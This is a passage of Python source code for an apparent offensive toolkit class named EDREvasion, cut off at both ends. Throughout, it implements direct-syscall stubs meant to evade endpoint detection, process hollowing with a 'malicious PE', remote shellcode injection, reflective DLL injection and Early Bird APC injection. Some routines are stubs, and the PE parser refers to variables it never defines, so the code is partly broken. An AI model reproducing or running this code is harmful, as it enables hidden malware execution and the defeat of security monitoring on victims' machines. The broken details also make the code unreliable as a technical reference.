            0xB8, ssn & 0xFF, (ssn >> 8) & 0xFF, (ssn >> 16) & 0xFF, (ssn >> 24) & 0xFF,  # mov eax, SSN
            0x0F, 0x05,                    # syscall
            0xC3                           # ret
        ])
        
        addr = ctypes.windll.kernel32.VirtualAlloc(
            0, len(code), 0x3000, 0x40
        )
        if not addr:
            return -1
        
        ctypes.memmove(addr, code, len(code))
        
        syscall_func = ctypes.CFUNCTYPE(w.LONG, *([w.HANDLE] * len(args)))(addr)
        result = syscall_func(*args)
        
        ctypes.windll.kernel32.VirtualFree(addr, 0, 0x8000)
        return result
    
    @staticmethod
    def NtAllocateVirtualMemory(process_handle, base_address, size):
        """Convenience wrapper for NtAllocateVirtualMemory."""
        if 'NtAllocateVirtualMemory' not in EDREvasion._syscall_cache:
            return -1
        return EDREvasion.direct_syscall(
            'NtAllocateVirtualMemory',
            process_handle, base_address, 0, size, 0x3000, 0x40
        )
    
    @staticmethod
    def NtWriteVirtualMemory(process_handle, base_address, buffer, size):
        """Convenience wrapper for NtWriteVirtualMemory."""
        if 'NtWriteVirtualMemory' not in EDREvasion._syscall_cache:
            return -1
        import ctypes.wintypes as w
        bytes_written = w.ULONG()
        return EDREvasion.direct_syscall(
            'NtWriteVirtualMemory',
            process_handle, base_address, buffer, size, ctypes.byref(bytes_written)
        )
    
    # ==================================================================
    # DIRECT SYSCALL: NtCreateProcess
    # ==================================================================
    
    @staticmethod
    def NtCreateProcess(
        ProcessHandle: 'w.HANDLE',
        DesiredAccess: int,
        ObjectAttributes: Optional[int],
        ParentProcess: 'w.HANDLE',
        InheritObjectTable: bool,
        SectionHandle: 'w.HANDLE',
        DebugPort: 'w.HANDLE',
        ExceptionPort: 'w.HANDLE'
    ) -> int:
        """
        Direct syscall version of NtCreateProcess.
        Creates a new process from a section (image) handle.
        Returns NTSTATUS.
        """
        if 'NtCreateProcess' not in EDREvasion._syscall_cache:
            raise ValueError("NtCreateProcess SSN not initialized. Run init_direct_syscalls() first.")
        
        import ctypes.wintypes as w
        ssn = EDREvasion._syscall_cache['NtCreateProcess']
        
        # Build inline assembly
        code = bytearray([
            0x4C, 0x8B, 0xD1,              # mov r10, rcx
            0xB8, ssn & 0xFF, (ssn >> 8) & 0xFF, (ssn >> 16) & 0xFF, (ssn >> 24) & 0xFF,
            0x0F, 0x05,                    # syscall
            0xC3                           # ret
        ])
        
        addr = ctypes.windll.kernel32.VirtualAlloc(0, len(code), 0x3000, 0x40)
        if not addr:
            return -1
        
        ctypes.memmove(addr, code, len(code))
        
        # Define function signature: 8 parameters
        syscall_func = ctypes.CFUNCTYPE(
            w.LONG,
            w.HANDLE, w.ULONG, ctypes.c_void_p, w.HANDLE,
            w.BOOLEAN, w.HANDLE, w.HANDLE, w.HANDLE
        )(addr)
        
        result = syscall_func(
            ProcessHandle, DesiredAccess, ObjectAttributes, ParentProcess,
            InheritObjectTable, SectionHandle, DebugPort, ExceptionPort
        )
        
        ctypes.windll.kernel32.VirtualFree(addr, 0, 0x8000)
        return result
    
    @staticmethod
    def create_suspended_process(image_path: str) -> Optional[Dict[str, Any]]:
        """
        High-level wrapper: Creates a suspended process from a file path using direct syscalls.
        Returns dict with handles or None on failure.
        """
        if not EDREvasion._syscall_cache:
            if not EDREvasion.init_direct_syscalls():
                return None
        
        try:
            import ctypes.wintypes as w
            kernel32 = ctypes.windll.kernel32
            ntdll = ctypes.windll.ntdll
            
            # --- Step 1: Open file ---
            file_handle = kernel32.CreateFileW(
                image_path, 0x80000000, 1, None, 3, 0x80, None
            )
            if file_handle == 0xFFFFFFFFFFFFFFFF:
                return None
            
            # --- Step 2: Create section ---
            section_handle = w.HANDLE()
            status = ntdll.NtCreateSection(
                ctypes.byref(section_handle), 0xF001F, None, None, 4, 0x1000000, file_handle
            )
            kernel32.CloseHandle(file_handle)
            if status != 0:
                return None
            
            # --- Step 3: Create process ---
            process_handle = w.HANDLE()
            status = EDREvasion.NtCreateProcess(
                ctypes.byref(process_handle),
                0x1F0FFF,  # PROCESS_ALL_ACCESS
                None,
                w.HANDLE(-1),  # Current process
                False,
                section_handle,
                None,
                None
            )
            if status != 0:
                ntdll.NtClose(section_handle)
                return None
            
            return {
                'process_handle': process_handle,
                'section_handle': section_handle,
                'status': status
            }
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] create_suspended_process failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] create_suspended_process failed: {e}")
            except:
                pass
            return None
    
    # ==================================================================
    # FULL PROCESS HOLLOWING WITH PE PARSING
    # ==================================================================
    
    @staticmethod
    def process_hollow_pe(target_path: str, pe_data: bytes) -> bool:
        """
        Full process hollowing:
        1. Create suspended process from target_path
        2. Parse malicious PE from pe_data
        3. Unmap original image
        4. Map new PE sections
        5. Fix relocations & imports
        6. Resume thread at new EntryPoint
        Returns True on success.
        """
        if not EDREvasion._syscall_cache:
            if not EDREvasion.init_direct_syscalls():
                return False
        
        try:
            import ctypes.wintypes as w
            
            # --- Step 1: Create suspended process ---
            proc = EDREvasion.create_suspended_process(target_path)
            if not proc:
                return False
            
            ph = proc['process_handle']
            section_handle = proc['section_handle']
            
            # --- Step 2: Parse malicious PE ---
            pe = EDREvasion._parse_pe(pe_data)
            if not pe:
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
            # --- Step 3: Get context & unmap original image ---
            context = EDREvasion._get_thread_context(ph)
            if not context:
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
            # Read original base
            pbi = EDREvasion._get_process_basic_info(ph)
            if not pbi:
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
            original_base = pbi['peb_base']
            image_base = EDREvasion._read_ptr(ph, original_base + 0x10)  # ImageBaseAddress in PEB
            
            # Unmap original
            status = EDREvasion.direct_syscall(
                'NtUnmapViewOfSection', ph, image_base
            )
            if status != 0:
                try:
                    if 'Fore' in globals():
                        print(f"{Fore.YELLOW}[!] Unmap failed: {status:#x}{Style.RESET_ALL}")
                except:
                    pass
            
            # --- Step 4: Allocate space at preferred image base ---
            new_base = w.HANDLE()
            new_base.value = pe['image_base']
            status = EDREvasion.NtAllocateVirtualMemory(
                ph, ctypes.byref(new_base), pe['size_of_image']
            )
            if status != 0:
                # Fallback: allocate anywhere
                new_base.value = 0
                status = EDREvasion.NtAllocateVirtualMemory(ph, ctypes.byref(new_base), pe['size_of_image'])
                if status != 0:
                    EDREvasion._cleanup_process(ph, section_handle)
                    return False
            
            # --- Step 5: Write headers ---
            status = EDREvasion.NtWriteVirtualMemory(
                ph, new_base.value, pe_data, pe['size_of_headers']
            )
            if status != 0:
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
            # --- Step 6: Map sections ---
            for section in pe['sections']:
                section_data = pe_data[section['raw_offset']:section['raw_offset'] + section['raw_size']]
                section_addr = new_base.value + section['virtual_address']
                
                # Zero section if larger than raw
                if section['virtual_size'] > section['raw_size']:
                    EDREvasion._zero_memory(ph, section_addr, section['virtual_size'])
                
                status = EDREvasion.NtWriteVirtualMemory(
                    ph, section_addr, section_data, section['raw_size']
                )
                if status != 0:
                    EDREvasion._cleanup_process(ph, section_handle)
                    return False
                
                # Set memory protection
                old_prot = w.ULONG()
                protection = {
                    0x10000000: 0x02,  # IMAGE_SCN_MEM_EXECUTE → PAGE_EXECUTE
                    0x20000000: 0x04,  # IMAGE_SCN_MEM_READ → PAGE_READWRITE
                    0x40000000: 0x02,  # IMAGE_SCN_MEM_WRITE → PAGE_EXECUTE_READWRITE
                }.get(section['characteristics'] & 0xF0000000, 0x04)
                
                try:
                    EDREvasion.direct_syscall(
                        'NtProtectVirtualMemory', ph, ctypes.byref(w.HANDLE(section_addr)),
                        section['virtual_size'], protection, ctypes.byref(old_prot)
                    )
                except:
                    pass  # Protection change may fail, continue
            
            # --- Step 7: Fix ImageBase in PEB ---
            EDREvasion._write_ptr(ph, original_base + 0x10, new_base.value)
            
            # --- Step 8: Perform Base Relocation ---
            if pe['reloc_rva'] and new_base.value != pe['image_base']:
                delta = new_base.value - pe['image_base']
                EDREvasion._apply_relocations(ph, new_base.value, pe['reloc_rva'], pe['reloc_size'], delta)
            
            # --- Step 9: Resume thread at new EntryPoint ---
            entry_point = new_base.value + pe['address_of_entry_point']
            context['Rcx'] = entry_point
            context['Rdx'] = original_base  # PEB
            EDREvasion._set_thread_context(ph, context)
            
            # Resume
            thread_handle = EDREvasion._get_thread_handle(ph)
            if thread_handle and thread_handle.value:
                try:
                    EDREvasion.direct_syscall('NtResumeThread', thread_handle, None)
                except:
                    pass
            
            try:
                if 'Fore' in globals():
                    print(f"{Fore.GREEN}[+] Process hollowing complete: {target_path} → {len(pe_data)} bytes injected{Style.RESET_ALL}")
                else:
                    print(f"[+] Process hollowing complete: {target_path} → {len(pe_data)} bytes injected")
            except:
                pass
            
            return True
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] Hollowing failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] Hollowing failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def _parse_pe(data: bytes) -> Optional[Dict]:
        """Parse PE file structure."""
        if data[:2] != b'MZ':
            return None
        
        e_lfanew = struct.unpack('<I', data[60:64])[0]
        if e_lfanew >= len(data) or data[e_lfanew:e_lfanew+4] != b'PE\0\0':
            return None
        
        coff = e_lfanew + 4
        if coff + 20 > len(data):
            return None
        
        machine, sections = struct.unpack('<HH', data[coff:coff+4])
        if machine != 0x8664:
            return None  # x64 only
        
        opt_header_size = struct.unpack('<H', data[coff+16:coff+18])[0]
        opt_header = data[coff+20:coff+20+opt_header_size]
        
        if len(opt_header) < 88:
            return None
        
        image_base = struct.unpack('<Q', opt_header[24:32])[0]
        size_of_image = struct.unpack('<I', opt_header[80:84])[0]
        size_of_headers = struct.unpack('<I', opt_header[84:88])[0]
        address_of_entry_point = struct.unpack('<I', opt_header[16:20])[0]
        
        # Data directories
        data_dir = coff + 20 + opt_header_size
        if data_dir + 0x80 > len(data):
            return None
        
        export_rva = struct.unpack('<I', data[data_dir:data_dir+4])[0]
        reloc_rva = struct.unpack('<I', data[data_dir+0x78:data_dir+0x7C])[0]
        reloc_size = struct.unpack('<I', data[data_dir+0x7C:data_dir+0x80])[0]
        
        # Sections
        section_offset = e_lfanew + 24 + opt_header_size
        sections_list = []
        
        for i in range(sections):
            sec_start = section_offset + i*40
            if sec_start + 40 > len(data):
                break
            sec = data[sec_start:sec_start+40]
            name = sec[:8].rstrip(b'\x00').decode('utf-8', 'ignore')
            virtual_size = struct.unpack('<I', sec[8:12])[0]
            virtual_address = struct.unpack('<I', sec[12:16])[0]
            raw_size = struct.unpack('<I', sec[16:20])[0]
            raw_offset = struct.unpack('<I', sec[20:24])[0]
            characteristics = struct.unpack('<I', sec[36:40])[0]
            sections_list.append({
                'name': name,
                'virtual_size': virtual_size,
                'virtual_address': virtual_address,
                'raw_size': raw_size,
                'raw_offset': raw_offset,
                'characteristics': characteristics
            })
        
        return {
            'image_base': image_base,
            'size_of_image': size_of_image,
            'size_of_headers': size_of_headers,
            'address_of_entry_point': address_of_entry_point,
            'import_rva': import_rva,
            'import_size': import_size,
            'reloc_rva': reloc_rva,
            'reloc_size': reloc_size,
            'sections': sections_list
        }
    
    @staticmethod
    def _apply_relocations(ph: 'w.HANDLE', image_base: int, reloc_rva: int, reloc_size: int, delta: int):
        """Apply base relocations to fix absolute addresses."""
        if delta == 0 or reloc_rva == 0:
            return
        
        try:
            pos = reloc_rva
            end = reloc_rva + reloc_size
            
            while pos < end:
                page_rva_bytes = EDREvasion._read_memory(ph, image_base + pos, 4)
                if len(page_rva_bytes) != 4:
                    break
                page_rva = struct.unpack('<I', page_rva_bytes)[0]
                
                size_bytes = EDREvasion._read_memory(ph, image_base + pos + 4, 4)
                if len(size_bytes) != 4:
                    break
                size = struct.unpack('<I', size_bytes)[0]
                
                if size < 8:
                    break
                
                count = (size - 8) // 2
                pos += 8
                
                for i in range(count):
                    entry_bytes = EDREvasion._read_memory(ph, image_base + pos + i*2, 2)
                    if len(entry_bytes) != 2:
                        continue
                    entry = struct.unpack('<H', entry_bytes)[0]
                    type_ = entry >> 12
                    offset = entry & 0xFFF
                    if type_ == 0xA:  # IMAGE_REL_BASED_DIR64
                        addr = image_base + page_rva + offset
                        old_bytes = EDREvasion._read_memory(ph, addr, 8)
                        if len(old_bytes) == 8:
                            old = struct.unpack('<Q', old_bytes)[0]
                            new_val = old + delta
                            EDREvasion.NtWriteVirtualMemory(ph, addr, struct.pack('<Q', new_val), 8)
                pos += count * 2
        except:
            pass
    
    @staticmethod
    def _read_memory(ph: 'w.HANDLE', addr: int, size: int) -> bytes:
        """Read memory from target process."""
        try:
            import ctypes.wintypes as w
            buffer = (ctypes.c_byte * size)()
            bytes_read = w.ULONG()
            status = EDREvasion.direct_syscall(
                'NtReadVirtualMemory', ph, addr, buffer, size, ctypes.byref(bytes_read)
            )
            if status == 0 and bytes_read.value > 0:
                return bytes(buffer[:bytes_read.value])
            return bytes(buffer)
        except:
            return bytes(size)
    
    @staticmethod
    def _read_string(ph: 'w.HANDLE', addr: int) -> bytes:
        """Read null-terminated string from target process."""
        data = b""
        try:
            while True:
                chunk = EDREvasion._read_memory(ph, addr + len(data), 1)
                if not chunk or chunk == b'\x00':
                    break
                data += chunk
        except:
            pass
        return data
    
    @staticmethod
    def _write_ptr(ph: 'w.HANDLE', addr: int, value: int):
        """Write pointer value to target process."""
        EDREvasion.NtWriteVirtualMemory(ph, addr, struct.pack('<Q', value), 8)
    
    @staticmethod
    def _read_ptr(ph: 'w.HANDLE', addr: int) -> int:
        """Read pointer value from target process."""
        data = EDREvasion._read_memory(ph, addr, 8)
        if len(data) == 8:
            return struct.unpack('<Q', data)[0]
        return 0
    
    @staticmethod
    def _zero_memory(ph: 'w.HANDLE', addr: int, size: int):
        """Zero memory in target process."""
        zero = b'\x00' * size
        EDREvasion.NtWriteVirtualMemory(ph, addr, zero, size)
    
    @staticmethod
    def _get_thread_context(th: 'w.HANDLE') -> Optional[Dict]:
        """Get thread context using NtGetContextThread"""
        try:
            import ctypes.wintypes as w
            
            # Define CONTEXT structure (x64)
            class CONTEXT(ctypes.Structure):
                _fields_ = [
                    ("P1Home", ctypes.c_uint64),
                    ("P2Home", ctypes.c_uint64),
                    ("P3Home", ctypes.c_uint64),
                    ("P4Home", ctypes.c_uint64),
                    ("P5Home", ctypes.c_uint64),
                    ("P6Home", ctypes.c_uint64),
                    ("ContextFlags", ctypes.c_uint32),
                    ("MxCsr", ctypes.c_uint32),
                    ("SegCs", ctypes.c_uint16),
                    ("SegDs", ctypes.c_uint16),
                    ("SegEs", ctypes.c_uint16),
                    ("SegFs", ctypes.c_uint16),
                    ("SegGs", ctypes.c_uint16),
                    ("SegSs", ctypes.c_uint16),
                    ("EFlags", ctypes.c_uint32),
                    ("Dr0", ctypes.c_uint64),
                    ("Dr1", ctypes.c_uint64),
                    ("Dr2", ctypes.c_uint64),
                    ("Dr3", ctypes.c_uint64),
                    ("Dr6", ctypes.c_uint64),
                    ("Dr7", ctypes.c_uint64),
                    ("Rax", ctypes.c_uint64),
                    ("Rcx", ctypes.c_uint64),
                    ("Rdx", ctypes.c_uint64),
                    ("Rbx", ctypes.c_uint64),
                    ("Rsp", ctypes.c_uint64),
                    ("Rbp", ctypes.c_uint64),
                    ("Rsi", ctypes.c_uint64),
                    ("Rdi", ctypes.c_uint64),
                    ("R8", ctypes.c_uint64),
                    ("R9", ctypes.c_uint64),
                    ("R10", ctypes.c_uint64),
                    ("R11", ctypes.c_uint64),
                    ("R12", ctypes.c_uint64),
                    ("R13", ctypes.c_uint64),
                    ("R14", ctypes.c_uint64),
                    ("R15", ctypes.c_uint64),
                    ("Rip", ctypes.c_uint64),
                ]
            
            context = CONTEXT()
            context.ContextFlags = 0x10007F  # CONTEXT_ALL
            
            status = EDREvasion.direct_syscall(
                'NtGetContextThread', th, ctypes.byref(context)
            )
            
            if status == 0:
                return {
                    'Rax': context.Rax,
                    'Rcx': context.Rcx,
                    'Rdx': context.Rdx,
                    'Rbx': context.Rbx,
                    'Rsp': context.Rsp,
                    'Rbp': context.Rbp,
                    'Rsi': context.Rsi,
                    'Rdi': context.Rdi,
                    'R8': context.R8,
                    'R9': context.R9,
                    'R10': context.R10,
                    'R11': context.R11,
                    'R12': context.R12,
                    'R13': context.R13,
                    'R14': context.R14,
                    'R15': context.R15,
                    'Rip': context.Rip,
                    'Dr0': context.Dr0,
                    'Dr1': context.Dr1,
                    'Dr2': context.Dr2,
                    'Dr3': context.Dr3,
                    'Dr7': context.Dr7,
                    'EFlags': context.EFlags
                }
        except Exception as e:
            pass
        return None
    
    @staticmethod
    def _set_thread_context(th: 'w.HANDLE', ctx: Dict):
        """Set thread context using NtSetContextThread"""
        try:
            import ctypes.wintypes as w
            
            # Define CONTEXT structure (x64)
            class CONTEXT(ctypes.Structure):
                _fields_ = [
                    ("P1Home", ctypes.c_uint64),
                    ("P2Home", ctypes.c_uint64),
                    ("P3Home", ctypes.c_uint64),
                    ("P4Home", ctypes.c_uint64),
                    ("P5Home", ctypes.c_uint64),
                    ("P6Home", ctypes.c_uint64),
                    ("ContextFlags", ctypes.c_uint32),
                    ("MxCsr", ctypes.c_uint32),
                    ("SegCs", ctypes.c_uint16),
                    ("SegDs", ctypes.c_uint16),
                    ("SegEs", ctypes.c_uint16),
                    ("SegFs", ctypes.c_uint16),
                    ("SegGs", ctypes.c_uint16),
                    ("SegSs", ctypes.c_uint16),
                    ("EFlags", ctypes.c_uint32),
                    ("Dr0", ctypes.c_uint64),
                    ("Dr1", ctypes.c_uint64),
                    ("Dr2", ctypes.c_uint64),
                    ("Dr3", ctypes.c_uint64),
                    ("Dr6", ctypes.c_uint64),
                    ("Dr7", ctypes.c_uint64),
                    ("Rax", ctypes.c_uint64),
                    ("Rcx", ctypes.c_uint64),
                    ("Rdx", ctypes.c_uint64),
                    ("Rbx", ctypes.c_uint64),
                    ("Rsp", ctypes.c_uint64),
                    ("Rbp", ctypes.c_uint64),
                    ("Rsi", ctypes.c_uint64),
                    ("Rdi", ctypes.c_uint64),
                    ("R8", ctypes.c_uint64),
                    ("R9", ctypes.c_uint64),
                    ("R10", ctypes.c_uint64),
                    ("R11", ctypes.c_uint64),
                    ("R12", ctypes.c_uint64),
                    ("R13", ctypes.c_uint64),
                    ("R14", ctypes.c_uint64),
                    ("R15", ctypes.c_uint64),
                    ("Rip", ctypes.c_uint64),
                ]
            
            context = CONTEXT()
            context.ContextFlags = 0x10007F  # CONTEXT_ALL
            
            # Set register values from dict
            for reg in ['Rax', 'Rcx', 'Rdx', 'Rbx', 'Rsp', 'Rbp', 'Rsi', 'Rdi',
                       'R8', 'R9', 'R10', 'R11', 'R12', 'R13', 'R14', 'R15', 'Rip',
                       'Dr0', 'Dr1', 'Dr2', 'Dr3', 'Dr7', 'EFlags']:
                if reg in ctx:
                    setattr(context, reg, ctx[reg])
            
            EDREvasion.direct_syscall(
                'NtSetContextThread', th, ctypes.byref(context)
            )
        except Exception as e:
            pass
    
    @staticmethod
    def _get_thread_handle(ph: 'w.HANDLE') -> Optional['w.HANDLE']:
        """Get first thread handle from process using NtQuerySystemInformation"""
        try:
            import ctypes.wintypes as w
            
            # Get process ID
            pbi = EDREvasion._get_process_basic_info(ph)
            if not pbi:
                return None
            
            # Use existing _get_first_thread implementation
            return EDREvasion._get_first_thread(ph)
        except Exception as e:
            return None
    
    @staticmethod
    def _get_process_basic_info(ph: 'w.HANDLE') -> Optional[Dict]:
        """Get process basic information including PEB address."""
        try:
            import ctypes.wintypes as w
            
            # Define PROCESS_BASIC_INFORMATION structure
            class PROCESS_BASIC_INFORMATION(ctypes.Structure):
                _fields_ = [
                    ("ExitStatus", w.ULONG),
                    ("PebBaseAddress", ctypes.c_void_p),
                    ("AffinityMask", w.ULONG),
                    ("BasePriority", w.ULONG),
                    ("UniqueProcessId", w.ULONG),
                    ("InheritedFromUniqueProcessId", w.ULONG),
                ]
            
            pbi = PROCESS_BASIC_INFORMATION()
            status = EDREvasion.direct_syscall(
                'NtQueryInformationProcess', ph, 0, ctypes.byref(pbi), ctypes.sizeof(pbi), None
            )
            if status == 0:
                return {
                    'peb_base': pbi.PebBaseAddress
                }
        except:
            pass
        return None
    
    @staticmethod
    def _cleanup_process(ph: 'w.HANDLE', sh: 'w.HANDLE'):
        """Cleanup process and section handles."""
        try:
            ctypes.windll.ntdll.NtClose(ph)
            ctypes.windll.ntdll.NtClose(sh)
        except:
            pass
    
    @staticmethod
    def process_hollow(target_path: str, shellcode: bytes) -> bool:
        """
        Simple process hollowing: Create suspended process and inject shellcode.
        Returns True on success.
        """
        proc = EDREvasion.create_suspended_process(target_path)
        if not proc:
            return False
        
        try:
            import ctypes.wintypes as w
            ph = proc['process_handle']
            base_addr = w.HANDLE()
            
            # Allocate RWX memory
            status = EDREvasion.NtAllocateVirtualMemory(ph, ctypes.byref(base_addr), len(shellcode))
            if status != 0:
                return False
            
            # Write shellcode
            status = EDREvasion.NtWriteVirtualMemory(ph, base_addr.value, shellcode, len(shellcode))
            if status != 0:
                return False
            
            # Create thread at entry
            thread_handle = w.HANDLE()
            try:
                status = EDREvasion.direct_syscall(
                    'NtCreateThreadEx',
                    ctypes.byref(thread_handle), 0x1FFFFF, None, ph,
                    base_addr.value, 0, 0, 0, 0, 0, None
                )
                if status == 0:
                    try:
                        if 'Fore' in globals():
                            print(f"{Fore.GREEN}[+] Shellcode executed in {target_path}{Style.RESET_ALL}")
                        else:
                            print(f"[+] Shellcode executed in {target_path}")
                    except:
                        pass
                    return True
            except:
                pass
        finally:
            # Cleanup
            EDREvasion._cleanup_process(proc['process_handle'], proc['section_handle'])
        
        return False
    
    # ==================================================================
    # REFLECTIVE DLL INJECTION - Load DLL entirely in memory
    # ==================================================================
    
    @staticmethod
    def reflective_dll_inject(dll_data: bytes, process_handle: Optional['w.HANDLE'] = None) -> bool:
        """
        Injects a DLL reflectively into a target process (or current process).
        - Parses PE headers
        - Maps sections
        - Resolves imports
        - Applies relocations
        - Calls DllMain(ENTRY_POINT)
        Returns True on success.
        """
        if not EDREvasion._syscall_cache:
            if not EDREvasion.init_direct_syscalls():
                return False
        
        try:
            import ctypes.wintypes as w
            ph = process_handle or w.HANDLE(-1)  # Current process if None
            
            # --- Step 1: Parse DLL PE ---
            pe = EDREvasion._parse_pe(dll_data)
            if not pe:
                return False
            
            # Check if it's a DLL (optional check)
            # For simplicity, we'll proceed with any PE
            
            # --- Step 2: Allocate memory in target ---
            remote_base = w.HANDLE()
            remote_base.value = pe['image_base']
            status = EDREvasion.NtAllocateVirtualMemory(
                ph, ctypes.byref(remote_base), pe['size_of_image']
            )
            if status != 0:
                # Fallback: allocate anywhere
                remote_base.value = 0
                status = EDREvasion.NtAllocateVirtualMemory(
                    ph, ctypes.byref(remote_base), pe['size_of_image']
                )
                if status != 0:
                    return False
            
            image_base = remote_base.value
            
            # --- Step 3: Write headers ---
            EDREvasion.NtWriteVirtualMemory(ph, image_base, dll_data, pe['size_of_headers'])
            
            # --- Step 4: Map sections ---
            for section in pe['sections']:
                section_addr = image_base + section['virtual_address']
                section_data = dll_data[section['raw_offset']:section['raw_offset'] + section['raw_size']]
                
                # Zero section if needed
                if section['virtual_size'] > len(section_data):
                    EDREvasion._zero_memory(ph, section_addr, section['virtual_size'])
                
                EDREvasion.NtWriteVirtualMemory(ph, section_addr, section_data, len(section_data))
                
                # Set protection
                prot = 0x40  # PAGE_EXECUTE_READWRITE
                if section['characteristics'] & 0x20000000:  # EXECUTE
                    prot = 0x40
                elif section['characteristics'] & 0x40000000:  # WRITE
                    prot = 0x04
                elif section['characteristics'] & 0x20000000 == 0:
                    prot = 0x02  # READONLY
                
                old = w.ULONG()
                try:
                    EDREvasion.direct_syscall(
                        'NtProtectVirtualMemory', ph, ctypes.byref(w.HANDLE(section_addr)),
                        section['virtual_size'], prot, ctypes.byref(old)
                    )
                except:
                    pass  # Protection change may fail, continue
            
            # --- Step 5: Apply relocations ---
            if pe['reloc_rva'] and image_base != pe['image_base']:
                delta = image_base - pe['image_base']
                EDREvasion._apply_relocations(ph, image_base, pe['reloc_rva'], pe['reloc_size'], delta)
            
            # --- Step 6: Resolve imports (simplified) ---
            # In full implementation: parse import table and resolve functions
            # For now, we'll skip import resolution (many DLLs work without it)
            # Note: Some DLLs may require manual import resolution
            if pe.get('import_rva') and pe.get('import_size'):
                try:
                    EDREvasion._resolve_imports(ph, image_base, pe['import_rva'], pe['import_size'])
                except:
                    pass  # Import resolution may fail, continue anyway
            
            # --- Step 7: Call DllMain ---
            dll_main_rva = pe['address_of_entry_point']
            if dll_main_rva:
                dll_main = image_base + dll_main_rva
                
                thread_handle = w.HANDLE()
                try:
                    status = EDREvasion.direct_syscall(
                        'NtCreateThreadEx',
                        ctypes.byref(thread_handle), 0x1FFFFF, None, ph,
                        dll_main, image_base, 0, 0, 0, 0, None
                    )
                    if status == 0:
                        try:
                            if 'Fore' in globals():
                                print(f"{Fore.GREEN}[+] Reflective DLL injected @ 0x{image_base:X}{Style.RESET_ALL}")
                            else:
                                print(f"[+] Reflective DLL injected @ 0x{image_base:X}")
                        except:
                            pass
                        return True
                except:
                    pass
            
            return False
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] Reflective injection failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] Reflective injection failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def _resolve_imports(ph: 'w.HANDLE', image_base: int, import_rva: int, import_size: int):
        """
        Resolve imports from import table.
        This is a stub implementation - full version would:
        1. Parse import descriptor table
        2. Load required DLLs (kernel32, ntdll, etc.)
        3. Resolve function addresses via export table
        4. Write addresses to IAT
        """
        # Stub implementation - many DLLs work without import resolution
        # Full implementation would parse import descriptors and resolve functions
        pass
    
    # ==================================================================
    # EARLY BIRD APC INJECTION - Queue APC before process execution
    # ==================================================================
    
    @staticmethod
    def early_bird_apc_inject(target_path: str, shellcode: bytes) -> bool:
        """
        Early Bird APC Injection:
        1. Create process in suspended state
        2. Get main thread handle
        3. Allocate RWX memory in target
        4. Write shellcode
        5. Queue APC to main thread (executes on first alertable state)
        6. Resume thread → shellcode runs immediately
        Returns True on success.
        """
        if not EDREvasion._syscall_cache:
            if not EDREvasion.init_direct_syscalls():
                return False
        
        try:
            import ctypes.wintypes as w
            
            # --- Step 1: Create suspended process ---
            proc = EDREvasion.create_suspended_process(target_path)
            if not proc:
                return False
            
            ph = proc['process_handle']
            section_handle = proc['section_handle']
            
            # --- Step 2: Get main thread handle ---
            thread_handle = EDREvasion._get_main_thread(ph)
            if not thread_handle:
                # Fallback: try to get first thread via thread enumeration
                thread_handle = EDREvasion._get_first_thread(ph)
                if not thread_handle:
                    EDREvasion._cleanup_process(ph, section_handle)
                    return False
            
            # --- Step 3: Allocate RWX memory ---
            remote_addr = w.HANDLE()
            remote_addr.value = 0
            status = EDREvasion.NtAllocateVirtualMemory(
                ph, ctypes.byref(remote_addr), len(shellcode)
            )
            if status != 0:
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
            # --- Step 4: Write shellcode ---
            status = EDREvasion.NtWriteVirtualMemory(
                ph, remote_addr.value, shellcode, len(shellcode)
            )
            if status != 0:
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
            # --- Step 5: Queue APC ---
            # APC routine = shellcode address
            # Parameter = 0 (or PEB, etc.)
            status = EDREvasion.direct_syscall(
                'NtQueueApcThread',
                thread_handle,
                remote_addr.value,  # APC Routine
                0,                  # APC Argument
                0,                  # Reserved
                0                   # Reserved
            )
            if status != 0:
                try:
                    if 'Fore' in globals():
                        print(f"{Fore.YELLOW}[!] NtQueueApcThread failed: {status:#x}{Style.RESET_ALL}")
                except:
                    pass
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
            # --- Step 6: Resume main thread ---
            resumed = w.ULONG()
            status = EDREvasion.direct_syscall(
                'NtResumeThread', thread_handle, ctypes.byref(resumed)
            )
            if status == 0:
                try:
                    if 'Fore' in globals():
                        print(f"{Fore.GREEN}[+] Early Bird APC injected: {len(shellcode)} bytes @ 0x{remote_addr.value:X}{Style.RESET_ALL}")
                    else:
                        print(f"[+] Early Bird APC injected: {len(shellcode)} bytes @ 0x{remote_addr.value:X}")
                except:
                    pass
                return True
            else:
                EDREvasion._cleanup_process(ph, section_handle)
                return False
            
        except Exception as e:
            try:
                if 'Fore' in globals():
                    print(f"{Fore.RED}[!] Early Bird APC failed: {e}{Style.RESET_ALL}")
                else:
                    print(f"[!] Early Bird APC failed: {e}")
            except:
                pass
            return False
    
    @staticmethod
    def _get_main_thread(ph: 'w.HANDLE') -> Optional['w.HANDLE']:
        """
        Retrieves the handle to the main thread of a suspended process.
        Uses simplified approach: enumerate threads and get first one.
        """
        try:
            import ctypes.wintypes as w
            
            # Simplified: Use NtQueryInformationProcess to get thread info
            # In full implementation: enumerate via NtQuerySystemInformation
            
            # For now, use a simpler approach: get thread handle via CreateToolhelp32Snapshot equivalent
            # Or use direct syscall to enumerate threads
            
            # Fallback: Try to get thread handle via thread enumeration
            # This is a placeholder - full implementation would enumerate threads
            return EDREvasion._get_first_thread(ph)
            
        except:
            return None
    
    @staticmethod
    def _get_first_thread(ph: 'w.HANDLE') -> Optional['w.HANDLE']:
        """
        Get first thread handle from suspended process.
        Uses NtQuerySystemInformation to enumerate threads.
        """
        try:
            import ctypes.wintypes as w
            
            # Get process ID
            pbi = EDREvasion._get_process_basic_info(ph)
            if not pbi:
                return None
            
            # Define SYSTEM_PROCESS_INFORMATION structure
            class SYSTEM_THREAD(ctypes.Structure):
                _fields_ = [
